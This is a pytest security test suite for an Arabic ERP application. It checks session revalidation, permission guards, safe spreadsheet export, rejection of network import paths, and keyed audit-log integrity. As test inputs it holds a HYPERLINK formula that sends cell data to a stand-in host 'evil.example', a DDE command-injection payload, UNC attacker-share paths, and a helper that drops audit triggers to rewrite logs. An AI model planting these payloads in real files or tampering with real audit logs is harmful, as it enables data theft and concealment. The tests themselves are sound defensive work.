# -*- coding: utf-8 -*-
"""تقوية الأمان (تدقيق 2026-12-19):
- الجلسات: session_version + إعادة التحقق من جدول المستخدمين مع كل تحميل للصفحة (الصلاحيات من القاعدة لا من الجلسة).
- الصلاحيات داخل المحرك لكل حذف وإدارة المستخدمين والأدوار والاستعادة؛ سطح المكتب يعكس بدل الحذف.
- حقن المعادلات: كل كاتب xlsx/csv يمر من safe_export.
- استيراد المجلد: مسارات الشبكة (UNC) مرفوضة قبل أي وصول للقرص؛ وخيار المجلد للمتصفح على الخادم فقط.
- سجل التدقيق: توقيع مفتاحي (HMAC) للأمام فقط + مرساة خارجية، دون المساس بالسجلات القائمة."""
import io
import os
import re
import sqlite3

import openpyxl
import pandas as pd
import pytest

from conftest import ROOT, bank
from elhagry_core import audit as A
from elhagry_core import engine as E
from elhagry_core import hansa_import as H
from elhagry_core import safe_export as S

DIRECT = "المدير الرئيسي فقط"
NO_PERM = "ليس لديك صلاحية"
ADMIN_ONLY = "لمدير النظام فقط"
KEY = "unit-test-audit-key-0123456789-abcdefghij"


def as_user(F, name, is_admin=False, perms=()):
    F.set_current_user(name, "test", dict(user_id=None, username=name, is_admin=is_admin, perms=set(perms)))


def as_main_admin(F):
    as_user(F, F.main_admin_user(), True, F.ALL_PERMISSION_KEYS)


def blocked(F, msg, fn, *a, **kw):
    with pytest.raises(F.UserError, match=msg):
        fn(*a, **kw)


def passes_guard(msg, fn, *a, **kw):
    """المستخدم المخوَّل يتجاوز فحص الصلاحية (قد تفشل العملية لاحقاً لسبب آخر، مثل مستند غير موجود)."""
    try:
        fn(*a, **kw)
    except Exception as e:  # noqa: BLE001
        assert not re.search(msg, str(e)), str(e)


# ============================================================ 2) الجلسات
def _new_user(F, name="clerk1", perms=("customers", "statement")):
    F.save_user_account(None, name, "موظف", "Passw0rd1", "Passw0rd1", False, True, list(perms))
    with F.db() as conn:
        uid = conn.execute("SELECT user_id FROM users WHERE username=?", (name,)).fetchone()[0]
    return uid, F.authenticate(name, "Passw0rd1", "web")


def _version(F, uid):
    with F.db() as conn:
        return conn.execute("SELECT session_version FROM users WHERE user_id=?", (uid,)).fetchone()[0]


def test_session_version_bumps_on_credentials_and_revalidates(erp):
    F = erp
    uid, sess = _new_user(F)
    assert sess["session_version"] == _version(F, uid)
    assert F.session_user(sess)["perms"] == {"customers", "statement"}

    # الصلاحيات وحدها: لا خروج، والجلسة تأخذ الصلاحيات الجديدة من القاعدة فوراً
    v0 = _version(F, uid)
    F.save_user_account(uid, "clerk1", "موظف", "", "", False, True, ["customers"])
    assert _version(F, uid) == v0
    fresh = F.session_user(sess)
    assert fresh is not None and fresh["perms"] == {"customers"}

    # تغيير كلمة المرور ← الجلسة القديمة تنتهي، والدخول الجديد يعمل بالإصدار الجديد
    F.save_user_account(uid, "clerk1", "موظف", "NewPassw0rd2", "NewPassw0rd2", False, True, ["customers"])
    assert _version(F, uid) == v0 + 1
    assert F.session_user(sess) is None
    sess2 = F.authenticate("clerk1", "NewPassw0rd2", "web")
    assert F.session_user(sess2) is not None

    # الإيقاف ← تنتهي؛ الحذف ← تنتهي
    F.save_user_account(uid, "clerk1", "موظف", "", "", False, False, ["customers"])
    assert F.session_user(sess2) is None
    F.delete_user_account(uid)
    assert F.session_user(sess2) is None


def test_session_bump_trigger_catches_every_path(erp):
    """المشغّل يلتقط أي مسار (سطح المكتب، استعادة دخول المدير من .env، SQL مباشر) — لا تحديث يدوي في كل دالة."""
    F = erp
    uid, sess = _new_user(F, "clerk2")
    v0 = _version(F, uid)
    with F.db() as conn:
        conn.execute("UPDATE users SET failed_attempts=3, last_login='2026-12-19 10:00:00' WHERE user_id=?", (uid,))
    assert _version(F, uid) == v0                                   # عدادات الدخول لا تُخرج المستخدم
    with F.db() as conn:
        conn.execute("UPDATE users SET password_hash=? WHERE user_id=?", (E.hash_password("Other-Passw0rd"), uid))
    assert _version(F, uid) == v0 + 1 and F.session_user(sess) is None
    with F.db() as conn:
        conn.execute("UPDATE users SET is_admin=1 WHERE user_id=?", (uid,))
    assert _version(F, uid) == v0 + 2
    # تحديث بلا تغيير فعلي (مثل ensure_main_admin مع كل تشغيل) لا يُخرج أحداً
    main = F.main_admin_user()
    with F.db() as conn:
        mid = conn.execute("SELECT user_id FROM users WHERE username=?", (main,)).fetchone()[0]
    vm = _version(F, mid)
    F.init_db()
    F.init_db()
    assert _version(F, mid) == vm
    # session_version لا يظهر كتعديل في سجل التدقيق
    assert not [r for r in F.list_audit_log(q="session_version") if "session_version" in (r[7] or "")]


def test_web_session_ends_after_password_change_and_reloads_perms(erp):
    pytest.importorskip("streamlit")
    import time
    from streamlit.testing.v1 import AppTest
    F = erp
    uid, sess = _new_user(F, "clerk3", ("customers", "statement"))

    def run(user, page):
        at = AppTest.from_file(os.path.join(ROOT, "streamlit_app.py"), default_timeout=120)
        at.session_state["user"] = user
        at.session_state["last_seen"] = time.time()
        at.session_state["nav"] = page
        at.run()
        assert not at.exception, [e.message for e in at.exception]
        return at

    at = run(sess, "statement")
    assert "user" in at.session_state and not any("تسجيل الدخول" in m.value for m in at.markdown)
    # سحب صفحة «كشف الحساب» من القاعدة ← الصفحة لا تُفتح لنفس الجلسة (الصلاحيات من القاعدة)
    F.save_user_account(uid, "clerk3", "موظف", "", "", False, True, ["customers"])
    at = run(sess, "statement")
    assert at.session_state["user"]["perms"] == {"customers"}
    # تغيير كلمة المرور ← الجلسة القديمة تُرد لشاشة الدخول مع رسالة واضحة
    F.save_user_account(uid, "clerk3", "موظف", "NewPassw0rd3", "NewPassw0rd3", False, True, ["customers"])
    at = run(sess, "customers")
    assert "user" not in at.session_state
    assert any("تسجيل الدخول" in m.value for m in at.markdown)
    assert any(F.SESSION_ENDED_MSG in w.value for w in at.warning)
    assert F.list_audit_log(user="clerk3", action=F.ACT_LOGOUT)


# ============================================================ 3) الصلاحيات داخل المحرك
def test_posted_document_deletes_are_main_admin_only(world):
    F = world["F"]
    v = F.save_voucher("قبض", "2026-01-12", bank(F), F.CAT_PARTNER, world["cust"], 50, None, "")
    as_user(F, "clerk", perms={"modify", "cash", "journal", "discounts", "returns"})
    for fn, args in ((F.delete_voucher, (v,)), (F.delete_journal_entry, (999999,)), (F.delete_invoice, ("sales", 999999)),
                     (F.delete_post_discount, (999999,))):
        blocked(F, DIRECT, fn, *args)
    # البديل المتاح للمستخدم المخوَّل: القيد العكسي
    rid = F.reverse_voucher(v, "2026-01-13", "تصحيح اختبار")
    with F.db() as conn:
        assert F.voucher_link_info(conn, v)["reversed_by"] == rid      # الأصلي باقٍ ومربوط بالعكسي
    # المدير الرئيسي فقط يحذف (المحرك يتجاوز فحص الصلاحية)
    as_main_admin(F)
    for fn, args in ((F.delete_journal_entry, (999999,)), (F.delete_invoice, ("sales", 999999)),
                     (F.delete_post_discount, (999999,))):
        passes_guard(DIRECT, fn, *args)
    # مدير غير رئيسي لا يحذف مستنداً مسجلاً
    as_user(F, "other.admin", True, F.ALL_PERMISSION_KEYS)
    blocked(F, DIRECT, F.delete_journal_entry, 999999)
    F.set_current_user("tester", "test")


def test_master_data_deletes_need_modify(erp):
    F = erp
    as_user(F, "viewer", perms={"customers", "inventory", "reps", "journal"})
    for fn, args in ((F.delete_partner, ("C9999",)), (F.delete_item, ("X-1",)), (F.delete_rep, (999999,)),
                     (F.delete_attachment, (999999,)), (F.delete_return, (999999,)), (F.reverse_journal, (999999, "2026-01-01"))):
        blocked(F, NO_PERM, fn, *args)
    as_user(F, "editor", perms={"customers", "inventory", "reps", "journal", "modify"})
    for fn, args in ((F.delete_partner, ("C9999",)), (F.delete_item, ("X-1",)), (F.delete_rep, (999999,)),
                     (F.delete_attachment, (999999,)), (F.delete_return, (999999,)), (F.reverse_journal, (999999, "2026-01-01"))):
        passes_guard(NO_PERM, fn, *args)
    F.set_current_user("tester", "test")


def test_users_roles_restore_are_admin_only(erp):
    F = erp
    as_user(F, "clerk", perms={"customers", "modify", "company"})
    blocked(F, ADMIN_ONLY, F.save_user_account, None, "sneaky", "x", "Passw0rd1", "Passw0rd1", True, True, [])
    blocked(F, ADMIN_ONLY, F.delete_user_account, 1)
    blocked(F, ADMIN_ONLY, F.save_role, None, "دور", ["customers"])
    blocked(F, ADMIN_ONLY, F.delete_role, 1)
    blocked(F, ADMIN_ONLY, F.restore_database, b"SQLite format 3\x00")
    with F.db() as conn:
        assert conn.execute("SELECT COUNT(*) FROM users WHERE username='sneaky'").fetchone()[0] == 0
    as_user(F, "boss", True, F.ALL_PERMISSION_KEYS)
    passes_guard(ADMIN_ONLY, F.restore_database, b"not a database")
    rid, _ = F.save_role(None, "دور اختبار", ["customers"])
    F.delete_role(rid)
    F.set_current_user("tester", "test")


def test_desktop_uses_reversals_not_hard_deletes():
    src = open(os.path.join(ROOT, "elhagry_desktop", "app.py"), encoding="utf-8").read()
    for fn in ("delete_voucher(", "delete_journal_entry(", "delete_post_discount("):
        assert fn not in src, f"سطح المكتب ما زال يستدعي {fn}"
    assert "_engine.reverse_voucher(" in src and "_engine.reverse_journal(" in src and "cancel_post_discount(" in src
    assert "is_direct_editor(self.user)" in src    # حذف الفاتورة: المدير الرئيسي فقط، وغيره يُوجَّه للمرتجع الكامل


# ============================================================ 4) حقن المعادلات
EVIL = '=HYPERLINK("http://evil.example/?"&A1,"افتح")'


def _xlsx_types(data, sheet=None):
    wb = openpyxl.load_workbook(io.BytesIO(data) if isinstance(data, bytes) else data)
    ws = wb[sheet] if sheet else wb.active
    return {c.value: c.data_type for row in ws.iter_rows() for c in row if isinstance(c.value, str)}


def test_xlsx_and_csv_writers_neutralize_formulas(tmp_path):
    df = pd.DataFrame({"الطرف": [EVIL, "+cmd|' /C calc'!A0", "@SUM(1)", "عادي"], "المبلغ": [1.5, -2, 3, 4]})
    buf = io.BytesIO()
    S.write_xlsx(buf, df, sheet_name="كشف")
    types = _xlsx_types(buf.getvalue())
    assert types[EVIL] == "s" and all(t == "s" for t in types.values())
    S.write_csv(df, tmp_path / "x.csv")
    text = (tmp_path / "x.csv").read_text(encoding="utf-8-sig")
    assert "'" + EVIL.replace('"', '""') in text and "'@SUM(1)" in text and "-2" in text and "'-2" not in text


def test_app_writers_route_through_safe_export(world, tmp_path):
    F = world["F"]
    F.save_partner_record("customer", world["cust"][0], EVIL)
    # تقرير عام (export_report_xlsx) فيه اسم الطرف الخبيث
    rep = F.Report("تقرير", [("الطرف", "t"), ("المبلغ", "m")], [(EVIL, 1.0)], None, [EVIL], "")
    p = tmp_path / "r.xlsx"
    F.export_report_xlsx(str(p), rep)
    assert all(t == "s" for t in _xlsx_types(str(p)).values())
    # قائمة الجرد: النصوص محايدة ومعادلة «الفرق» المقصودة باقية
    with F.db() as conn:
        conn.execute("UPDATE inventory SET item_name=?, quantity=5 WHERE item_code='ELH-T1'", (EVIL,))
    p2 = tmp_path / "stock.xlsx"
    F.build_stocktake_xlsx(str(p2), hide_zero=False)
    ws = openpyxl.load_workbook(p2).active
    cells = {c.coordinate: c for row in ws.iter_rows() for c in row}
    evil_cells = [c for c in cells.values() if c.value == EVIL]
    assert evil_cells and all(c.data_type == "s" for c in evil_cells)
    assert any(c.data_type == "f" and str(c.value).startswith("=IF(F") for c in cells.values())


def test_no_raw_spreadsheet_writer_outside_safe_export():
    pat = re.compile(r"\.to_excel\(|\.to_csv\(|\bwb\.save\(|ExcelWriter\(")
    offenders = []
    for base in ("elhagry_core", "elhagry_desktop"):
        for name in os.listdir(os.path.join(ROOT, base)):
            if name.endswith(".py") and name != "safe_export.py":
                for i, line in enumerate(open(os.path.join(ROOT, base, name), encoding="utf-8"), 1):
                    if pat.search(line):
                        offenders.append(f"{base}/{name}:{i}")
    for i, line in enumerate(open(os.path.join(ROOT, "streamlit_app.py"), encoding="utf-8"), 1):
        if pat.search(line):
            offenders.append(f"streamlit_app.py:{i}")
    assert not offenders, offenders


# ============================================================ 5أ) مجلد الاستيراد
@pytest.mark.parametrize("p", [r"\\attacker\share", "//attacker/share", r"\\?\UNC\attacker\share", r"\\.\pipe\x",
                               r' "\\attacker\share" ', "\\/attacker/share"])
def test_network_paths_rejected_before_any_disk_access(p, monkeypatch):
    def boom(*a, **k):
        raise AssertionError("لا وصول للقرص/الشبكة لمسار شبكة")
    monkeypatch.setattr("glob.glob", boom)
    monkeypatch.setattr(os.path, "isdir", boom)
    assert H.is_network_path(p)
    with pytest.raises(E.UserError, match="مسارات الشبكة"):
        H.detect_hansa_files(p)
    from elhagry_core import assets
    assert assets.find_ledger_file(p) is None


def test_local_folder_still_works(tmp_path):
    assert not H.is_network_path(str(tmp_path)) and not H.is_network_path(r"C:\HansaWorld\2026-12-06")
    assert H.check_local_folder(f' "{tmp_path}" ') == str(tmp_path)
    with pytest.raises(E.UserError, match="لا توجد ملفات"):
        H.detect_hansa_files(str(tmp_path))


def test_folder_mode_hidden_for_remote_browser(erp, monkeypatch):
    """متصفح من جهاز آخر (AppTest ليس localhost) لا يرى «مجلد على هذا الجهاز» ولو كانت الجلسة تطلبه."""
    pytest.importorskip("streamlit")
    import time
    from streamlit.testing.v1 import AppTest
    F = erp
    monkeypatch.delenv("ELHAGRY_FOLDER_IMPORT", raising=False)
    monkeypatch.delenv("ELHAGRY_OPEN_LOCAL", raising=False)
    at = AppTest.from_file(os.path.join(ROOT, "streamlit_app.py"), default_timeout=120)
    at.session_state["user"] = F.authenticate(F.main_admin_user(), os.environ["ELHAGRY_ADMIN_PASSWORD"])
    at.session_state["last_seen"] = time.time()
    at.session_state["nav"] = "import"
    at.session_state["hw_folder"] = r"\\attacker\share"
    at.run()
    assert not at.exception, [e.message for e in at.exception]
    src_ctl = [s for s in at.segmented_control if s.key == "hw_src"]
    opts = list(src_ctl[0].options) if src_ctl else []
    assert len(opts) == 1 and "رفع الملفات" in opts[0] and not any("مجلد" in o for o in opts)   # تسميات العرض
    assert not [t for t in at.text_input if t.key == "hw_folder"]


def test_folder_mode_only_for_browser_on_server():
    src = open(os.path.join(ROOT, "streamlit_app.py"), encoding="utf-8").read()
    body = src[src.index("def browser_on_server"):src.index("def browser_on_server") + 900]
    assert "ELHAGRY_OPEN_LOCAL" not in body and "ip_address is None" in body
    assert body.index("ON_STREAMLIT_CLOUD") < body.index("ELHAGRY_FOLDER_IMPORT")   # Cloud لا يُفعَّل أبداً
    assert '["upload", "folder"] if local else ["upload"]' in src
    assert 'if src_mode == "folder" and local:' in src
    assert "check_local_folder, folder" in src   # لا يُحفظ مسار شبكة في الإعدادات


# ============================================================ 5ب) التوقيع المفتاحي والمرساة الخارجية
@pytest.fixture
def audit_env(erp, tmp_path, monkeypatch):
    monkeypatch.setattr(E, "DATA_DIR", str(tmp_path))
    monkeypatch.delenv(A.AUDIT_KEY_ENV, raising=False)
    return erp


def _rows(F):
    with F.db() as conn:
        return conn.execute("SELECT log_id, row_hash, row_mac FROM audit_log ORDER BY log_id").fetchall()


def _tamper(F, sql, args=()):
    """تلاعب خارجي بالملف (كما يفعل من يملك القاعدة): إسقاط الحماية، التعديل، ثم إعادتها."""
    con = sqlite3.connect(E.DB_FILE)
    con.execute("DROP TRIGGER IF EXISTS audit_log_no_update")
    con.execute("DROP TRIGGER IF EXISTS audit_log_no_delete")
    con.execute(sql, args)
    for s in A.GUARD_TRIGGERS.values():
        con.execute(s)
    con.commit()
    con.close()


def _events(F, n, tag):
    for i in range(n):
        F.save_partner_record("customer", None, f"{tag} {i}")


def test_keyed_hash_is_forward_only_and_keeps_legacy_rows_valid(audit_env, monkeypatch):
    F = audit_env
    _events(F, 3, "قبل المفتاح")
    legacy = _rows(F)
    assert legacy and all(m is None for _, _, m in legacy)
    assert F.verify_audit_chain()[0]
    monkeypatch.setenv(A.AUDIT_KEY_ENV, KEY)
    _events(F, 3, "بعد المفتاح")
    rows = _rows(F)
    assert rows[:len(legacy)] == legacy                             # السجلات القائمة لم تُلمس إطلاقاً
    new = rows[len(legacy):]
    assert new and all(m and m.startswith(f"v1:{A.key_id(KEY.encode())}:") for _, _, m in new)
    st = A.audit_integrity_status()
    assert st["chain_ok"] and st["key_set"] and st["signed"] == len(new) and st["unsigned_after"] == 0
    assert st["anchor"] == "ok"
    # مفتاح آخر (بيئة أخرى): ليس تزويراً، بل «غير قابل للتحقق»
    monkeypatch.setenv(A.AUDIT_KEY_ENV, "another-key-" + "x" * 40)
    assert F.verify_audit_chain()[0]
    assert A.audit_integrity_status()["other_key"] == len(new)
    # بلا مفتاح: السلسلة سليمة والتوقيعات «غير متحقق منها»
    monkeypatch.delenv(A.AUDIT_KEY_ENV)
    assert F.verify_audit_chain()[0] and A.audit_integrity_status()["unverified"] == len(new)
    # مفتاح قصير يُتجاهل مع تنبيه
    monkeypatch.setenv(A.AUDIT_KEY_ENV, "short")
    assert A.audit_integrity_status()["key_short"]


def test_keyed_hash_detects_rewrite_with_recomputed_chain(audit_env, monkeypatch):
    """من يملك الملف يعدّل حقلاً غير مغطى بالبصمة الأصلية (الواجهة source) — السلسلة لا تكشفه، التوقيع يكشفه."""
    F = audit_env
    monkeypatch.setenv(A.AUDIT_KEY_ENV, KEY)
    _events(F, 2, "موقّع")
    lid = _rows(F)[-1][0]
    _tamper(F, "UPDATE audit_log SET source='desktop' WHERE log_id=?", (lid,))
    ok, _, bad = F.verify_audit_chain()
    assert not ok and bad == lid


def test_anchor_detects_truncation_rewrite_and_mac_stripping(audit_env, monkeypatch):
    F = audit_env
    monkeypatch.setenv(A.AUDIT_KEY_ENV, KEY)
    _events(F, 4, "مرساة")
    assert A.audit_integrity_status()["anchor"] == "ok"
    last = _rows(F)[-1][0]
    # حذف آخر السطور: السلسلة المتبقية سليمة، والمرساة تكشف النقص
    _tamper(F, "DELETE FROM audit_log WHERE log_id >= ?", (last - 1,))
    assert F.verify_audit_chain()[0]
    assert A.audit_integrity_status()["anchor"] == "behind"


def test_anchor_detects_stripped_signatures(audit_env, monkeypatch):
    F = audit_env
    monkeypatch.setenv(A.AUDIT_KEY_ENV, KEY)
    _events(F, 2, "توقيع")
    _tamper(F, "UPDATE audit_log SET row_mac=NULL")
    monkeypatch.delenv(A.AUDIT_KEY_ENV)                              # المهاجم بلا مفتاح
    assert F.verify_audit_chain()[0]
    assert A.audit_integrity_status()["anchor"] == "mac_stripped"


def test_anchor_detects_edited_anchor_file(audit_env, monkeypatch):
    import json
    F = audit_env
    monkeypatch.setenv(A.AUDIT_KEY_ENV, KEY)
    _events(F, 2, "ملف")
    p = A.anchor_path()
    data = json.load(open(p, encoding="utf-8"))
    data["log_id"] -= 1
    json.dump(data, open(p, "w", encoding="utf-8"))
    assert A.audit_integrity_status()["anchor"] == "bad_sig"


def test_reset_and_restore_reanchor_without_false_alarm(audit_env, monkeypatch):
    F = audit_env
    monkeypatch.setenv(A.AUDIT_KEY_ENV, KEY)
    _events(F, 3, "قبل النسخة")
    backup = open(F.backup_database("t"), "rb").read()
    _events(F, 3, "بعد النسخة")
    head_before = A.read_anchor()["log_id"]
    F.set_current_user("tester", "test")
    F.restore_database(backup)                                     # نسخة أقدم مقصودة: لا تنبيه «حذف آخر السجل»
    st = A.audit_integrity_status()
    assert st["chain_ok"] and st["anchor"] == "ok"
    ev = F.list_audit_log(q="audit_head_before_restore")[0]
    assert f'"log_id": {head_before}' in ev[9]                    # الانقطاع موثَّق في السجل المستعاد
    F.reset_transactions("2026", clear_audit=True)
    st = A.audit_integrity_status()
    assert st["chain_ok"] and st["anchor"] == "ok" and st["rows"] >= 1


def test_audit_page_shows_integrity_status(audit_env, monkeypatch):
    pytest.importorskip("streamlit")
    import time
    from streamlit.testing.v1 import AppTest
    F = audit_env
    monkeypatch.setenv(A.AUDIT_KEY_ENV, KEY)
    _events(F, 1, "صفحة")
    user = F.authenticate(F.main_admin_user(), os.environ["ELHAGRY_ADMIN_PASSWORD"])
    at = AppTest.from_file(os.path.join(ROOT, "streamlit_app.py"), default_timeout=120)
    at.session_state["user"] = user
    at.session_state["last_seen"] = time.time()
    at.session_state["nav"] = "audit"
    at.run()
    assert not at.exception and not [e.value for e in at.error]
    assert any("سلسلة البصمات سليمة" in s.value for s in at.success)
    assert any("التوقيع المفتاحي مفعّل" in c.value for c in at.caption)
    assert any("المرساة الخارجية مطابقة" in c.value for c in at.caption)
